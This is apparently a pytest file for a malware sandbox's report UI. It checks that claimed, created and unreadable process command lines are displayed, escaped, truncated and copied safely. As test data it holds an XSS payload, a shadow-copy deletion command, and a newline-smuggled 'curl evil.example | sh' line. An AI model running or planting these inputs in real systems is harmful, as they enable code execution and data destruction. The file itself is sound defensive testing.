"""A process's own command line on the job page, and beside it the ones it was only
said to have: its creator's word (`claimed_command_line`), the one it was created
with and did not run with (`created_command_line`), and that its own could not be
read (`command_line_unread`). The sample chooses the texts."""

from __future__ import annotations

import html
import json
import re

import cape_fixture as F
import pytest
from sandbox_platform import cape
from test_ui_report import _job

OWN = "vssadmin.exe delete shadows /all"
SAID = "vssadmin.exe list volumes"
HOSTILE = "\"><img src=x onerror=alert(1)><script>alert(1)</script></pre>"


def document(own=OWN, **more) -> dict:
    doc = F.document()
    process = next(p for p in doc["behavior"]["processes"] if p["seqid"] == 11)
    process["environ"] = {**process.get("environ", {}), "CommandLine": own}
    process.update(more)
    return doc


@pytest.fixture
def page(client, conn, put_object):
    def get(path: str, **what) -> tuple[str, str]:
        job = _job(conn, put_object, objects={"cape_results.json": json.dumps(document(**what)).encode()})
        answer = client.get(f"/ui/jobs/{job}/{path}")
        assert answer.status_code == 200
        return " ".join(html.unescape(re.sub(r"<[^>]+>", " ", answer.text)).split()), answer.text
    return get


TREE, PANEL = "tabs?tab=behaviour", "process/11"


def test_the_creators_word_is_beside_the_processs_own(page):
    text, _ = page(TREE, claimed_command_line=SAID)
    assert text.count("another command line claimed") == 1 and OWN in text and SAID not in text
    text, _ = page(PANEL, claimed_command_line=SAID)
    assert f"Command line {OWN} Claimed command line {SAID} What its parent process had in its memory after the call." in text
    assert "Created with" not in text
    assert "laimed" not in page("process/10", claimed_command_line=SAID)[0], "the other process is an ordinary one"


def test_a_command_line_replaced_before_the_process_ran(page):
    assert "command line replaced before it ran" in page(TREE, created_command_line=SAID)[0]
    text, _ = page(PANEL, created_command_line=SAID)
    assert f"Command line {OWN} Created with {SAID} What Windows gave the process. It was replaced before the program ran" in text
    assert "Created with (empty) What Windows" in page(PANEL, created_command_line="")[0]


def test_one_that_could_not_be_read_is_not_an_empty_one(page):
    """... nor is what its creator said shown as the process's."""
    unread = {"own": "", "command_line_unread": True}
    text, _ = page(TREE, **unread, claimed_command_line=SAID)
    assert "command line not known" in text and SAID not in text
    text, _ = page(PANEL, **unread, claimed_command_line=SAID)
    assert "Command line not known It could not be read from the process itself." in text
    assert f"Claimed command line {SAID} Its parent process's word for it, which nothing confirms." in text
    text, _ = page(PANEL, **unread, created_command_line=SAID)
    assert f"Created with {SAID} What Windows gave the process. What it had when the program began to run could not be read." in text


def test_a_copied_command_line_is_one_line_that_no_terminal_obeys(page):
    """Pasted into a shell, a newline of the sample's would run what follows it."""
    _, sent = page(PANEL, own="a.exe \"x\"\ncurl evil.example | sh\r\x1b[2J\x9b1m \u00fc")
    [copied] = [html.unescape(c) for c in re.findall(r'data-copy="([^"]*)"', sent)]
    assert copied == 'a.exe "x"\\ncurl evil.example | sh\\r\\x1b[2J\\x9b1m \u00fc'
    _, sent = page(PANEL)
    assert f'data-copy="{OWN}"' in sent, "an ordinary one is copied as it is"


def test_an_ordinary_process_and_an_older_report_have_nothing_new(page):
    for more in ({}, {"command_line_unread": False}, {"claimed_command_line": None, "created_command_line": None}):
        for path in (TREE, PANEL):
            text, _ = page(path, **more)
            assert OWN in text and not re.search("command line (claimed|not known|replaced)|Created with|Claimed command", text), (path, more)


def test_every_text_is_escaped_and_has_an_end(page):
    for key in ("claimed_command_line", "created_command_line"):
        for path in (TREE, PANEL):
            _, markup = page(path, **{key: HOSTILE})
            assert "<img" not in markup and "<script>alert" not in markup, (key, path)
        assert HOSTILE in html.unescape(page(PANEL, **{key: HOSTILE})[1]), key
        markup = page(PANEL, **{key: "a" * 100_000})[1]
        assert "a" * 16_384 + cape.TRUNCATED in markup and "a" * 16_385 not in markup


@pytest.mark.parametrize("bad", [7, ["a"], {"a": 1}, "yes"])
def test_a_value_of_the_wrong_type_costs_no_process(bad):
    r = cape.parse(json.dumps(document(claimed_command_line=bad if bad != "yes" else 1, created_command_line=[bad],
                                       command_line_unread=bad)).encode()).report
    assert "processes" not in r.section_errors
    p = r.by_seqid[11]
    assert (p.claimed_command_line, p.created_command_line, p.command_line_unread, p.command_line_doubt) == (None, None, False, "")
